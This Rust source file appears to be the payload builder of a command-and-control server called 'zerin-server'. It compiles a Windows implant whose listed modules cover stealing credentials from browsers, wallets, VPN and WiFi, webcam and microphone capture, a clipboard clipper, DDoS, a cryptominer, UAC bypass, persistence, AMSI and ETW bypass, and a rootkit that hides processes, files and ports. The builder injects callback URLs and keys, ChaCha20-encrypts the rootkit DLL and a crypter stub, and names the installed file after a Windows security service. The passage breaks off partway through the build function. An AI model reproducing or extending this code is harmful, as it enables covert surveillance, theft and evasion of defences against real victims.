use std::path::{Path, PathBuf};
use std::time::Duration;
use rand::rngs::OsRng;
use rand::RngCore;
use serde::{Deserialize, Serialize};
use tokio::fs;
use tracing::{error, info};
use x25519_dalek::{PublicKey, StaticSecret};

use crate::crypto::ServerKeyPair;

/// Compilation timeout in seconds (sqlite3 amalgamation needs extra time on slow VPS).
const GCC_TIMEOUT_SECS: u64 = 300;

/// Python command: "python" on Windows, "python3" on Linux.
const PYTHON_CMD: &str = if cfg!(windows) { "python" } else { "python3" };

/// Source files (relative to agent root) matching build.ps1.
/// NOTE: `lib/sqlite3/sqlite3.c` is compiled separately and cached as a
/// pre-compiled object (see `CACHED_SOURCES`) because it is a ~230K-line
/// amalgamation that dominates compile time but never changes between builds.
const AGENT_SOURCES: &[&str] = &[
    "src/core/main.c",
    "src/core/config.c",
    "src/core/beacon.c",
    "src/core/debug.c",
    "src/core/base64.c",
    "src/crypto/keys.c",
    "src/crypto/chacha20.c",
    "src/crypto/poly1305.c",
    "src/crypto/aead.c",
    "src/crypto/x25519.c",
    "src/crypto/hkdf.c",
    "src/crypto/sha256.c",
    "src/crypto/random.c",
    "src/comms/http.c",
    "src/comms/transport.c",
    "src/comms/protocol.c",
    "src/commands/shell.c",
    "src/commands/file_ops.c",
    "src/commands/recon.c",
    "src/commands/handler.c",
    "src/commands/screenshot.c",
    "src/commands/network.c",
    "src/commands/registry.c",
    "src/commands/persist.c",
    "src/commands/persist_advanced.c",
    "src/commands/persist_install.c",
    "src/commands/environment.c",
    "src/commands/vnc.c",
    "src/commands/dxgi_capture.c",
    "src/commands/power.c",
    "src/commands/troll.c",
    "src/commands/chat.c",
    "src/commands/powershell.c",
    "src/commands/windows.c",
    "src/commands/installed_apps.c",
    "src/commands/specs.c",
    "src/commands/creds.c",
    "src/commands/creds_chromium.c",
    "src/commands/creds_firefox.c",
    "src/commands/creds_wifi.c",
    "src/commands/creds_windows.c",
    "src/commands/creds_apps.c",
    "src/commands/creds_wallets.c",
    "src/commands/creds_vpn.c",
    "src/commands/uac.c",
    "src/commands/clipper.c",
    "src/commands/webcam.c",
    "src/commands/microphone.c",
    "src/commands/socks5.c",
    "src/commands/ddos.c",
    "src/commands/miner.c",
    "src/evasion/strings.c",
    "src/evasion/syscalls.c",
    "src/evasion/sleep_obf.c",
    "src/evasion/evasion.c",
    "src/evasion/obf_strings_gen.c",
    "src/evasion/indirect_syscalls.c",
    "src/evasion/import_dilute.c",
    "src/evasion/etw.c",
    "src/evasion/anti_vm.c",
    "src/evasion/poly_junk.c",
    "src/rootkit/rootkit.c",
    "src/rootkit/unhook.c",
    "src/rootkit/amsi.c",
    "src/rootkit/inject.c",
    "src/rootkit/commands.c",
];

/// Heavy source files that are self-contained (no project header deps) and
/// never change between builds. Compiled once to .o and cached in
/// `<output_dir>/obj_cache/` to avoid recompiling every payload build.
const CACHED_SOURCES: &[(&str, &str)] = &[
    ("lib/sqlite3/sqlite3.c", "sqlite3.o"),
];

#[derive(Debug, Deserialize, Serialize)]
pub struct BuildRequest {
    pub name: String,
    pub callback_urls: Vec<String>,
    pub sleep_interval: u32,
    pub jitter_percent: u32,
    pub kill_date: i64,
    pub user_agent: String,
    pub output_format: String,
    pub debug: bool,
    pub persist_methods: Option<u32>,
    pub rootkit_enabled: Option<bool>,
    pub encryption_enabled: Option<bool>,
    pub anti_vm: Option<bool>,
    pub auto_elevate: Option<bool>,
    pub install_dir: Option<u32>,
    pub install_subdir: Option<String>,
    pub install_filename: Option<String>,
}

/// Valid persistence method flags (must match agent/include/config.h)
const PERSIST_VALID_MASK: u32 = 0x0FFF;

pub struct BuildResult {
    pub payload_id: String,
    pub file_path: PathBuf,
    pub file_size: u64,
    pub agent_pubkey_hex: String,
}

/// Format 32 bytes as a C byte array initializer: `{0xAB, 0xCD, ...}`
fn bytes_to_c_array(bytes: &[u8; 32]) -> String {
    let hex_parts: Vec<String> = bytes.iter().map(|b| format!("0x{:02X}", b)).collect();
    format!(
        "{{\n    {}\n}}",
        hex_parts
            .chunks(8)
            .map(|c| c.join(", "))
            .collect::<Vec<_>>()
            .join(",\n    ")
    )
}

/// Sanitize a string for safe interpolation into a C string literal.
/// Strips all control characters (newlines, null bytes, etc.) and escapes
/// backslashes and double quotes. Prevents C source code injection.
fn sanitize_for_c_string(s: &str) -> String {
    s.chars()
        .filter(|c| !c.is_control())
        .collect::<String>()
        .replace('\\', "\\\\")
        .replace('"', "\\\"")
}

/// Build the DEFAULT_URLS C initializer from the provided URLs.
fn urls_to_c_initializer(urls: &[String]) -> String {
    let entries: Vec<String> = urls.iter().map(|u| {
        let escaped = sanitize_for_c_string(u);
        format!("    \"{}\"", escaped)
    }).collect();
    format!("{{\n{},\n    NULL\n}}", entries.join(",\n"))
}

/// Extract unique ports from callback URLs for rootkit port hiding.
fn extract_ports_from_urls(urls: &[String]) -> Vec<u16> {
    let mut ports: Vec<u16> = urls.iter().filter_map(|url| {
        // Parse "http://host:port/path" or "https://host:port/path"
        let stripped = if url.starts_with("https://") {
            &url[8..]
        } else if url.starts_with("http://") {
            &url[7..]
        } else {
            return None;
        };
        // Find host:port (before any path)
        let host_port = stripped.split('/').next().unwrap_or(stripped);
        if let Some(colon_pos) = host_port.rfind(':') {
            host_port[colon_pos + 1..].parse::<u16>().ok()
        } else {
            // Default ports
            if url.starts_with("https://") { Some(443) } else { Some(80) }
        }
    }).collect();
    ports.sort();
    ports.dedup();
    ports
}

/// Format a list of ports as a C unsigned short array initializer.
fn ports_to_c_array(ports: &[u16]) -> String {
    let parts: Vec<String> = ports.iter().map(|p| p.to_string()).collect();
    format!("{{ {}, 0 }}", parts.join(", "))
}

/// ChaCha20 quarter round (RFC 8439).
fn chacha20_quarter_round(x: &mut [u32; 16], a: usize, b: usize, c: usize, d: usize) {
    x[a] = x[a].wrapping_add(x[b]); x[d] ^= x[a]; x[d] = x[d].rotate_left(16);
    x[c] = x[c].wrapping_add(x[d]); x[b] ^= x[c]; x[b] = x[b].rotate_left(12);
    x[a] = x[a].wrapping_add(x[b]); x[d] ^= x[a]; x[d] = x[d].rotate_left(8);
    x[c] = x[c].wrapping_add(x[d]); x[b] ^= x[c]; x[b] = x[b].rotate_left(7);
}

/// ChaCha20 stream cipher encryption (RFC 8439). Key = 32 bytes, nonce = 12 bytes.
fn chacha20_encrypt_bytes(key: &[u8; 32], nonce: &[u8; 12], data: &[u8]) -> Vec<u8> {
    let mut state = [0u32; 16];
    state[0] = 0x61707865;
    state[1] = 0x3320646e;
    state[2] = 0x79622d32;
    state[3] = 0x6b206574;
    for i in 0..8 {
        state[4 + i] = u32::from_le_bytes([
            key[i * 4], key[i * 4 + 1], key[i * 4 + 2], key[i * 4 + 3],
        ]);
    }
    state[12] = 0;
    state[13] = u32::from_le_bytes([nonce[0], nonce[1], nonce[2], nonce[3]]);
    state[14] = u32::from_le_bytes([nonce[4], nonce[5], nonce[6], nonce[7]]);
    state[15] = u32::from_le_bytes([nonce[8], nonce[9], nonce[10], nonce[11]]);

    let mut output = vec![0u8; data.len()];
    let mut offset = 0;
    while offset < data.len() {
        let mut x = state;
        for _ in 0..10 {
            chacha20_quarter_round(&mut x, 0, 4, 8, 12);
            chacha20_quarter_round(&mut x, 1, 5, 9, 13);
            chacha20_quarter_round(&mut x, 2, 6, 10, 14);
            chacha20_quarter_round(&mut x, 3, 7, 11, 15);
            chacha20_quarter_round(&mut x, 0, 5, 10, 15);
            chacha20_quarter_round(&mut x, 1, 6, 11, 12);
            chacha20_quarter_round(&mut x, 2, 7, 8, 13);
            chacha20_quarter_round(&mut x, 3, 4, 9, 14);
        }
        let mut block = [0u8; 64];
        for i in 0..16 {
            let val = x[i].wrapping_add(state[i]);
            block[i * 4..i * 4 + 4].copy_from_slice(&val.to_le_bytes());
        }
        state[12] = state[12].wrapping_add(1);
        let chunk = std::cmp::min(64, data.len() - offset);
        for i in 0..chunk {
            output[offset + i] = data[offset + i] ^ block[i];
        }
        offset += chunk;
    }
    output
}

/// Format a byte slice as a C hex array body: `\n    0xAA, 0xBB, ...`
fn bytes_to_c_hex(data: &[u8]) -> String {
    let mut s = String::with_capacity(data.len() * 6 + data.len() / 16 * 5);
    for (i, b) in data.iter().enumerate() {
        if i % 16 == 0 { s.push_str("\n    "); }
        s.push_str(&format!("0x{:02X}", b));
        if i < data.len() - 1 { s.push_str(", "); }
    }
    s
}

/// Generate an encrypted rootkit DLL header (ChaCha20-encrypted with random key).
fn generate_encrypted_rk_header(dll_bytes: &[u8]) -> String {
    let mut key = [0u8; 32];
    let mut nonce = [0u8; 12];
    OsRng.fill_bytes(&mut key);
    OsRng.fill_bytes(&mut nonce);

    let encrypted = chacha20_encrypt_bytes(&key, &nonce, dll_bytes);

    let mut h = String::with_capacity(encrypted.len() * 6 + 512);
    h.push_str("// Auto-generated by zerin-server builder — DO NOT EDIT\n");
    h.push_str(&format!("// Rootkit DLL: {} bytes (ChaCha20-encrypted)\n", dll_bytes.len()));
    h.push_str("#ifndef RK_DLL_BYTES_H\n#define RK_DLL_BYTES_H\n\n");
    h.push_str(&format!("static const unsigned char RK_DLL_KEY[32] = {{{}\n}};\n\n", bytes_to_c_hex(&key)));
    h.push_str(&format!("static const unsigned char RK_DLL_NONCE[12] = {{{}\n}};\n\n", bytes_to_c_hex(&nonce)));
    h.push_str(&format!("static const unsigned char RK_DLL_ENC[] = {{{}\n}};\n\n", bytes_to_c_hex(&encrypted)));
    h.push_str(&format!("static const unsigned int RK_DLL_ENC_SIZE = {};\n", dll_bytes.len()));
    h.push_str("\n#endif // RK_DLL_BYTES_H\n");
    h
}

/// Generate a crypter stub C source with the encrypted PE payload embedded.
fn generate_crypter_stub_source(pe_data: &[u8], template_path: &str) -> String {
    let mut key = [0u8; 32];
    let mut nonce = [0u8; 12];
    OsRng.fill_bytes(&mut key);
    OsRng.fill_bytes(&mut nonce);

    let encrypted = chacha20_encrypt_bytes(&key, &nonce, pe_data);

    let mut src = String::with_capacity(encrypted.len() * 6 + 1024);
    src.push_str("// Auto-generated crypter stub - DO NOT EDIT\n");
    src.push_str("#include <stdint.h>\n\n");

    src.push_str("static const uint8_t STUB_KEY[32] = {\n    ");
    for (i, b) in key.iter().enumerate() {
        src.push_str(&format!("0x{:02X}", b));
        if i < 31 { src.push_str(", "); }
        if (i + 1) % 16 == 0 && i < 31 { src.push_str("\n    "); }
    }
    src.push_str("\n};\n\n");

    src.push_str("static const uint8_t STUB_NONCE[12] = {\n    ");
    for (i, b) in nonce.iter().enumerate() {
        src.push_str(&format!("0x{:02X}", b));
        if i < 11 { src.push_str(", "); }
    }
    src.push_str("\n};\n\n");

    src.push_str(&format!("#define STUB_PAYLOAD_SIZE {}\n\n", pe_data.len()));
    src.push_str(&format!("static const uint8_t STUB_PAYLOAD[] = {{{}\n}};\n\n", bytes_to_c_hex(&encrypted)));
    src.push_str(&format!("#include \"{}\"\n", template_path));
    src
}

/// Patch config.c source with the given build parameters.
fn patch_config_source(
    source: &str,
    req: &BuildRequest,
    server_pubkey: &[u8; 32],
    agent_privkey: &[u8; 32],
    agent_pubkey: &[u8; 32],
    agent_id: &str,
) -> String {
    let mut patched = source.to_string();

    // Replace DEFAULT_URLS initializer
    let url_init = urls_to_c_initializer(&req.callback_urls);
    patched = regex_replace_block(
        &patched,
        r#"static const char \*DEFAULT_URLS\[\] = \{"#,
        "};",
        &format!("static const char *DEFAULT_URLS[] = {};", url_init),
    );

    // Replace DEFAULT_AGENT_ID
    patched = patched.replace(
        r#"static const char *DEFAULT_AGENT_ID = "00000000-0000-0000-0000-000000000000";"#,
        &format!(r#"static const char *DEFAULT_AGENT_ID = "{}";"#, agent_id),
    );

    // Replace DEFAULT_USER_AGENT
    let old_ua = find_string_literal(&patched, "DEFAULT_USER_AGENT");
    if let Some(old) = old_ua {
        patched = patched.replace(
            &old,
            &format!(
                r#"static const char *DEFAULT_USER_AGENT = "{}";"#,
                sanitize_for_c_string(&req.user_agent)
            ),
        );
    }

    // Replace key arrays
    patched = replace_byte_array(&patched, "DEFAULT_SERVER_PUBKEY", server_pubkey);
    patched = replace_byte_array(&patched, "DEFAULT_AGENT_PRIVKEY", agent_privkey);
    patched = replace_byte_array(&patched, "DEFAULT_AGENT_PUBKEY", agent_pubkey);

    // Replace sleep_interval (default in config.c is 5)
    patched = patched.replace(
        "cfg->sleep_interval = 5;",
        &format!("cfg->sleep_interval = {};", req.sleep_interval),
    );

    // Replace jitter_percent (default in config.c is 10)
    patched = patched.replace(
        "cfg->jitter_percent = 10;",
        &format!("cfg->jitter_percent = {};", req.jitter_percent),
    );

    // Replace kill_date
    patched = patched.replace(
        "cfg->kill_date = 0;",
        &format!("cfg->kill_date = {};", req.kill_date),
    );

    // Replace persist_methods (mask against valid flags to reject undefined bits)
    let mut persist = req.persist_methods.unwrap_or(0) & PERSIST_VALID_MASK;
    // COM hijack (0x0100) requires a DLL — strip it for exe builds
    if req.output_format == "exe" {
        persist &= !0x0100u32;
    }
    patched = patched.replace(
        "cfg->persist_methods = DEFAULT_PERSIST_METHODS;",
        &format!("cfg->persist_methods = {};", persist),
    );

    // Replace rootkit_enabled
    patched = patched.replace(
        "static uint32_t DEFAULT_ROOTKIT_ENABLED = 0;",
        &format!("static uint32_t DEFAULT_ROOTKIT_ENABLED = {};", if req.rootkit_enabled.unwrap_or(true) { 1 } else { 0 }),
    );

    // Replace auto_elevate
    patched = patched.replace(
        "static uint32_t DEFAULT_AUTO_ELEVATE = 1;",
        &format!("static uint32_t DEFAULT_AUTO_ELEVATE = {};", if req.auto_elevate.unwrap_or(true) { 1 } else { 0 }),
    );

    // Replace install location config
    patched = patched.replace(
        "cfg->install_dir = DEFAULT_INSTALL_DIR;",
        &format!("cfg->install_dir = {};", req.install_dir.unwrap_or(1)),
    );
    let subdir = req.install_subdir.as_deref().unwrap_or("Microsoft\\\\WindowsUpdate");
    patched = patched.replace(
        "strncpy(cfg->install_subdir, DEFAULT_INSTALL_SUBDIR, 63);",
        &format!("strncpy(cfg->install_subdir, \"{}\", 63);", sanitize_for_c_string(subdir)),
    );
    let filename = req.install_filename.as_deref().unwrap_or("SecurityHealthService.exe");
    patched = patched.replace(
        "strncpy(cfg->install_filename, DEFAULT_INSTALL_FILENAME, 63);",
        &format!("strncpy(cfg->install_filename, \"{}\", 63);", sanitize_for_c_string(filename)),
    );

    patched
}

/// Replace a `static const uint8_t NAME[32] = { ... };` block.
fn replace_byte_array(source: &str, name: &str, bytes: &[u8; 32]) -> String {
    let c_array = bytes_to_c_array(bytes);
    let pattern_start = format!("static const uint8_t {}[32] = {{", name);

    if let Some(start_idx) = source.find(&pattern_start) {
        // Find the closing `};`
        if let Some(rel_end) = source[start_idx..].find("};") {
            let end_idx = start_idx + rel_end + 2;
            let replacement = format!("static const uint8_t {}[32] = {};", name, c_array);
            let mut result = String::with_capacity(source.len());
            result.push_str(&source[..start_idx]);
            result.push_str(&replacement);
            result.push_str(&source[end_idx..]);
            return result;
        }
    }
    source.to_string()
}

/// Replace a block starting with `pattern_start` text and ending at `pattern_end`.
fn regex_replace_block(source: &str, _pattern_start_regex: &str, pattern_end: &str, replacement: &str) -> String {
    // Simple approach: find the DEFAULT_URLS declaration start and replace to end
    let marker = "static const char *DEFAULT_URLS[] = {";
    if let Some(start_idx) = source.find(marker) {
        if let Some(rel_end) = source[start_idx..].find(pattern_end) {
            let end_idx = start_idx + rel_end + pattern_end.len();
            let mut result = String::with_capacity(source.len());
            result.push_str(&source[..start_idx]);
            result.push_str(replacement);
            result.push_str(&source[end_idx..]);
            return result;
        }
    }
    source.to_string()
}

/// Find the full line declaring a static const char * variable.
fn find_string_literal(source: &str, var_name: &str) -> Option<String> {
    let prefix = format!("static const char *{} = ", var_name);
    for line in source.lines() {
        let trimmed = line.trim();
        if trimmed.starts_with(&prefix) {
            return Some(trimmed.to_string());
        }
    }
    None
}

/// Recursively copy a directory.
async fn copy_dir_recursive(src: &Path, dst: &Path) -> std::io::Result<()> {
    fs::create_dir_all(dst).await?;
    let mut entries = fs::read_dir(src).await?;
    while let Some(entry) = entries.next_entry().await? {
        let file_type = entry.file_type().await?;
        let dest_path = dst.join(entry.file_name());
        if file_type.is_dir() {
            Box::pin(copy_dir_recursive(&entry.path(), &dest_path)).await?;
        } else {
            fs::copy(entry.path(), &dest_path).await?;
        }
    }
    Ok(())
}

/// Detect the GCC internal directory and version.
///
/// On Windows MinGW the layout is `<root>/libexec/gcc/x86_64-w64-mingw32/<ver>/`.
/// On Linux (Debian/Ubuntu) the layout is `<root>/lib/gcc/x86_64-w64-mingw32/<ver>/`.
///
/// Returns `(gcc_internal_dir, version_string)` where `gcc_internal_dir` is "libexec"
/// or "lib" depending on which layout was found.
fn detect_gcc_version(mingw_root: &Path) -> Result<(String, String), String> {
    // Try "libexec" first (Windows MinGW), then "lib" (Linux cross-compiler)
    for dir_name in &["libexec", "lib"] {
        let target = mingw_root
            .join(dir_name)
            .join("gcc")
            .join("x86_64-w64-mingw32");

        if !target.exists() {
            continue;
        }

        let mut versions: Vec<String> = std::fs::read_dir(&target)
            .map_err(|e| format!("Failed to read {} dir: {}", dir_name, e))?
            .filter_map(|entry| {
                let entry = entry.ok()?;
                let name = entry.file_name().to_string_lossy().to_string();
                if name.chars().next().map(|c| c.is_ascii_digit()).unwrap_or(false)
                    && entry.file_type().ok()?.is_dir()
                {
                    Some(name)
                } else {
                    None
                }
            })
            .collect();

        versions.sort();
        if let Some(ver) = versions.last().cloned() {
            return Ok((dir_name.to_string(), ver));
        }
    }

    Err(format!(
        "MinGW GCC internal directory not found under {} (tried libexec/ and lib/)",
        mingw_root.display()
    ))
}

/// Resolve the GCC binary path: ZERIN_GCC_PATH env var, then the config value,
/// falling back to `which gcc` if the config default doesn't exist.
fn resolve_gcc_path(configured_path: &str) -> Result<String, String> {
    // If the configured path exists, use it directly
    if Path::new(configured_path).exists() {
        return Ok(configured_path.to_string());
    }

    // Try to find gcc on PATH: `where` on Windows, `which` on Linux
    let which_cmd = if cfg!(windows) { "where" } else { "which" };
    let which_arg = if cfg!(windows) { "gcc" } else { "x86_64-w64-mingw32-gcc" };
    let output = std::process::Command::new(which_cmd)
        .arg(which_arg)
        .output()
        .map_err(|e| format!("Failed to run '{} {}': {}", which_cmd, which_arg, e))?;

    if output.status.success() {
        let path = String::from_utf8_lossy(&output.stdout)
            .lines()
            .next()
            .unwrap_or("")
            .trim()
            .to_string();
        if !path.is_empty() && Path::new(&path).exists() {
            return Ok(path);
        }
    }

    Err(format!(
        "GCC not found at '{}' and PATH lookup failed. Set ZERIN_GCC_PATH.",
        configured_path
    ))
}

/// Ensure pre-compiled cached objects exist (e.g. sqlite3.o).
/// Compiles them from `agent_source_dir` if missing. Returns the cache dir path.
async fn ensure_cached_objects(
    agent_source_dir: &Path,
    output_dir: &Path,
    gcc_path: &str,
    gcc_internal_dir: &str,
    gcc_version: &str,
    mingw_path: &str,
    mingw_bin_dir: &Path,
) -> Result<PathBuf, String> {
    let cache_dir = output_dir.join("obj_cache");
    fs::create_dir_all(&cache_dir)
        .await
        .map_err(|e| format!("Failed to create obj_cache dir: {}", e))?;
    // Canonicalize to absolute path — GCC runs with current_dir(mingw_bin_dir)
    // so relative paths would resolve against /usr/bin/ instead of server workdir.
    let cache_dir = cache_dir.canonicalize()
        .map_err(|e| format!("Failed to canonicalize obj_cache dir: {}", e))?;

    for &(src_rel, obj_name) in CACHED_SOURCES {
        let cached_obj = cache_dir.join(obj_name);
        let src_file = agent_source_dir.join(src_rel);

        // Invalidate if source is newer than cached object
        let needs_compile = if cached_obj.exists() {
            let src_meta = fs::metadata(&src_file).await.ok();
            let obj_meta = fs::metadata(&cached_obj).await.ok();
            match (src_meta, obj_meta) {
                (Some(s), Some(o)) => {
                    s.modified().unwrap_or(std::time::SystemTime::UNIX_EPOCH)
                        > o.modified().unwrap_or(std::time::SystemTime::UNIX_EPOCH)
                }
                _ => true,
            }
        } else {
            true
        };

        if needs_compile {
            info!(src = %src_rel, "Compiling cached object (first-time or source changed)");
            let src_path_str = src_file.to_string_lossy().replace('\\', "/");
            let obj_path_str = cached_obj.to_string_lossy().replace('\\', "/");

            let mingw_root = Path::new(gcc_path)
                .parent()
                .and_then(|p| p.parent())
                .map(|p| p.display().to_string())
                .unwrap_or_default();
            let tool_prefix = format!("-B{}/{}/gcc/x86_64-w64-mingw32/{}/",
                mingw_root.replace('\\', "/"), gcc_internal_dir, gcc_version);
            let binutils_prefix = format!("-B{}/x86_64-w64-mingw32/bin/",
                mingw_root.replace('\\', "/"));

            // Include dir for sqlite3 (it needs its own header)
            let sqlite3_include = format!("-I{}", agent_source_dir.join("lib/sqlite3")
                .to_string_lossy().replace('\\', "/"));
            let include_flag = format!("-I{}", agent_source_dir.join("include")
                .to_string_lossy().replace('\\', "/"));

            let mut cmd = tokio::process::Command::new(gcc_path);
            cmd.args([
                &tool_prefix, &binutils_prefix,
                "-std=gnu11", "-w", "-O2", "-pipe",
                "-fno-stack-protector", "-fno-asynchronous-unwind-tables",
                "-ffunction-sections", "-fdata-sections",
                "-D_WIN32_WINNT=0x0601", "-DWINVER=0x0601",
                &include_flag, &sqlite3_include,
                "-c", &src_path_str,
                "-o", &obj_path_str,
            ]);
            cmd.current_dir(mingw_bin_dir);
            cmd.env("PATH", mingw_path);

            let output = tokio::time::timeout(
                Duration::from_secs(GCC_TIMEOUT_SECS),
                cmd.output(),
            )
            .await
            .map_err(|_| format!("Cached object compilation timed out for {}", src_rel))?
            .map_err(|e| format!("Failed to compile {}: {}", src_rel, e))?;

            if !output.status.success() {
                let stderr = String::from_utf8_lossy(&output.stderr);
                return Err(format!("Failed to compile cached object {}: {}", src_rel, stderr));
            }
            info!(src = %src_rel, obj = %obj_name, "Cached object compiled successfully");
        }
    }

    Ok(cache_dir)
}

/// Build a fresh agent binary with the given configuration.
pub async fn build_agent(
    req: &BuildRequest,
    server_keypair: &ServerKeyPair,
    agent_source_dir: &Path,
    output_dir: &Path,
    gcc_path: &str,
) -> Result<BuildResult, String> {
    let payload_id = uuid::Uuid::new_v4().to_string();
    let agent_id = uuid::Uuid::new_v4().to_string();
    let work_dir = output_dir.join(&payload_id);

    // Create working directory
    fs::create_dir_all(&work_dir)
        .await
        .map_err(|e| format!("Failed to create work dir: {}", e))?;

    // Canonicalize to absolute path so GCC @rsp file references work regardless of cwd
    let work_dir = work_dir.canonicalize()
        .map_err(|e| format!("Failed to canonicalize work dir: {}", e))?;

    // Canonicalize agent source dir too (may be relative like ./agent/)
    let agent_source_dir = agent_source_dir.canonicalize()
        .map_err(|e| format!("Failed to canonicalize agent source dir: {}", e))?;

    // Run the actual build logic; clean up work_dir on any error
    match build_agent_inner(req, server_keypair, &agent_source_dir, gcc_path, output_dir, &work_dir, &payload_id, &agent_id).await {
        Ok(result) => Ok(result),
        Err(e) => {
            let _ = fs::remove_dir_all(&work_dir).await;
            Err(e)
        }
    }
}

/// Inner build logic, separated so the caller can clean up work_dir on error.
async fn build_agent_inner(
    req: &BuildRequest,
    server_keypair: &ServerKeyPair,
    agent_source_dir: &Path,
    gcc_path: &str,
    output_dir: &Path,
    work_dir: &Path,
    payload_id: &str,
    agent_id: &str,
) -> Result<BuildResult, String> {
    // Copy agent source tree to temp working dir
    let temp_source = work_dir.join("source");
    copy_dir_recursive(agent_source_dir, &temp_source)
        .await
        .map_err(|e| format!("Failed to copy agent source: {}", e))?;

    // Generate fresh X25519 keypair for this agent
    let agent_private = StaticSecret::random_from_rng(OsRng);
    let agent_public = PublicKey::from(&agent_private);

    let agent_privkey_bytes: [u8; 32] = agent_private.to_bytes();
    let agent_pubkey_bytes: [u8; 32] = *agent_public.as_bytes();
    let server_pubkey_bytes = server_keypair.pubkey_bytes();

    // Read and patch config.c
    let config_path = temp_source.join("src/core/config.c");
    let config_source = fs::read_to_string(&config_path)
        .await
        .map_err(|e| format!("Failed to read config.c: {}", e))?;

    let patched = patch_config_source(
        &config_source,
        req,
        &server_pubkey_bytes,
        &agent_privkey_bytes,
        &agent_pubkey_bytes,
        agent_id,
    );

    fs::write(&config_path, &patched)
        .await
        .map_err(|e| format!("Failed to write patched config.c: {}", e))?;

    // Generate obfuscated strings (random key per build for polymorphic output)
    let gen_strings_script = temp_source.join("tools/generate_strings.py");
    let gen_strings_output = tokio::process::Command::new(PYTHON_CMD)
        .arg(gen_strings_script.to_string_lossy().as_ref())
        .arg("--outdir")
        .arg(temp_source.to_string_lossy().as_ref())
        .output()
        .await
        .map_err(|e| format!("Failed to run generate_strings.py: {}", e))?;

    if !gen_strings_output.status.success() {
        let stderr = String::from_utf8_lossy(&gen_strings_output.stderr);
        return Err(format!("String obfuscation failed: {}", stderr));
    }
    info!(payload_id = %payload_id, "Obfuscated strings generated");

    // Generate polymorphic obfuscation (random hash, config, strings, junk code)
    let gen_poly_script = temp_source.join("tools/generate_polymorphic.py");
    let gen_poly_output = tokio::process::Command::new(PYTHON_CMD)
        .arg(gen_poly_script.to_string_lossy().as_ref())
        .arg("--outdir")
        .arg(temp_source.to_string_lossy().as_ref())
        .output()
        .await
        .map_err(|e| format!("Failed to run generate_polymorphic.py: {}", e))?;

    if !gen_poly_output.status.success() {
        let stderr = String::from_utf8_lossy(&gen_poly_output.stderr);
        return Err(format!("Polymorphic generation failed: {}", stderr));
    }
    info!(payload_id = %payload_id, "Polymorphic obfuscation generated");

    // Resolve GCC path dynamically
    let gcc_path = resolve_gcc_path(gcc_path)?;
    let gcc_path = gcc_path.as_str();

    // Detect GCC version and internal directory layout (libexec on Windows, lib on Linux)
    let mingw_root_path = Path::new(gcc_path)
        .parent()
        .and_then(|p| p.parent())
        .ok_or_else(|| "Cannot determine MinGW root from GCC path".to_string())?;
    let (gcc_internal_dir, gcc_version) = detect_gcc_version(mingw_root_path)?;
    info!(payload_id = %payload_id, gcc_path = %gcc_path, gcc_version = %gcc_version, gcc_internal_dir = %gcc_internal_dir, "Config.c patched, starting GCC compilation");

    // Build rootkit DLL if enabled
    if req.rootkit_enabled.unwrap_or(true) {
        let rk_dll_sources = [
            "src/rootkit_dll/dllmain.c",
            "src/rootkit_dll/hooks.c",
            "src/rootkit_dll/peb.c",
            "src/rootkit_dll/reflective.c",
            "lib/minhook/src/hook.c",
            "lib/minhook/src/buffer.c",
            "lib/minhook/src/trampoline.c",
            "lib/minhook/src/hde/hde32.c",
            "lib/minhook/src/hde/hde64.c",
        ];

        let rk_source_paths: Vec<String> = rk_dll_sources
            .iter()
            .map(|s| {
                temp_source
                    .join(s)
                    .to_string_lossy()
                    .replace('\\', "/")
            })
            .collect();

        // Patch rootkit DLL config.h with correct ports and payload name
        let rk_config_path = temp_source.join("src/rootkit_dll/config.h");
        if let Ok(rk_config) = fs::read_to_string(&rk_config_path).await {
            let mut patched_rk = rk_config;

            // Patch TCP/UDP ports from callback URLs
            let ports = extract_ports_from_urls(&req.callback_urls);
            if !ports.is_empty() {
                let port_array = ports_to_c_array(&ports);
                patched_rk = patched_rk.replace(
                    "static const unsigned short HIDE_TCP_PORTS[] = { 8443, 0 };",
                    &format!("static const unsigned short HIDE_TCP_PORTS[] = {};", port_array),
                );
                patched_rk = patched_rk.replace(
                    "static const unsigned short HIDE_UDP_PORTS[] = { 8443, 0 };",
                    &format!("static const unsigned short HIDE_UDP_PORTS[] = {};", port_array),
                );
            }

            // Patch HIDE_PROCESSES and HIDE_FILES with payload exe name
            let payload_exe = format!("{}.exe", req.name);
            let payload_exe_w = format!("L\"{}\"", payload_exe);
            patched_rk = patched_rk.replace(
                "static const wchar_t *HIDE_PROCESSES[] = { L\"zerin.exe\", L\"ZerinUpdate.exe\", NULL };",
                &format!(
                    "static const wchar_t *HIDE_PROCESSES[] = {{ L\"zerin.exe\", L\"ZerinUpdate.exe\", {}, NULL }};",
                    payload_exe_w
                ),
            );
            patched_rk = patched_rk.replace(
                "static const wchar_t *HIDE_FILES[] = { L\"zerin.exe\", L\"ZerinUpdate.exe\", NULL };",
                &format!(
                    "static const wchar_t *HIDE_FILES[] = {{ L\"zerin.exe\", L\"ZerinUpdate.exe\", {}, NULL }};",
                    payload_exe_w
                ),
            );

            let _ = fs::write(&rk_config_path, &patched_rk).await;
        }

        let rk_dll_path = work_dir.join("zerin_rk.dll");
        let rk_header_path = temp_source.join("src/rootkit/rk_dll_bytes.h");

        let rk_include_dir = format!("-I{}", temp_source.join("include").to_string_lossy().replace('\\', "/"));
        let rk_minhook_include = format!("-I{}", temp_source.join("lib/minhook/include").to_string_lossy().replace('\\', "/"));
        let rk_dll_src_include = format!("-I{}", temp_source.join("src/rootkit_dll").to_string_lossy().replace('\\', "/"));

        let mingw_bin_rk = Path::new(gcc_path)
            .parent()
            .ok_or_else(|| "Cannot determine MinGW bin directory".to_string())?;
        let mingw_root_rk = mingw_bin_rk
            .parent()
            .ok_or_else(|| "Cannot determine MinGW root directory".to_string())?;

        // -B flags so GCC finds cc1/collect2/as
        let rk_tool_prefix = format!("-B{}/{}/gcc/x86_64-w64-mingw32/{}/",
            mingw_root_rk.display().to_string().replace('\\', "/"), gcc_internal_dir, gcc_version);
        let rk_binutils_prefix = format!("-B{}/x86_64-w64-mingw32/bin/",
            mingw_root_rk.display().to_string().replace('\\', "/"));

        // Build PATH for cc1 dependencies
        let rk_system_path = std::env::var("PATH").unwrap_or_default();
        let path_sep = if cfg!(windows) { ";" } else { ":" };
        let rk_mingw_path = format!(
            "{}{}{}{}{}{}{}",
            mingw_bin_rk.display(), path_sep,
            mingw_root_rk.join(&gcc_internal_dir).join("gcc").join("x86_64-w64-mingw32").join(&gcc_version).display(), path_sep,
            mingw_root_rk.join("x86_64-w64-mingw32").join("bin").display(), path_sep,
            rk_system_path
        );

        // Build GCC args for rootkit DLL
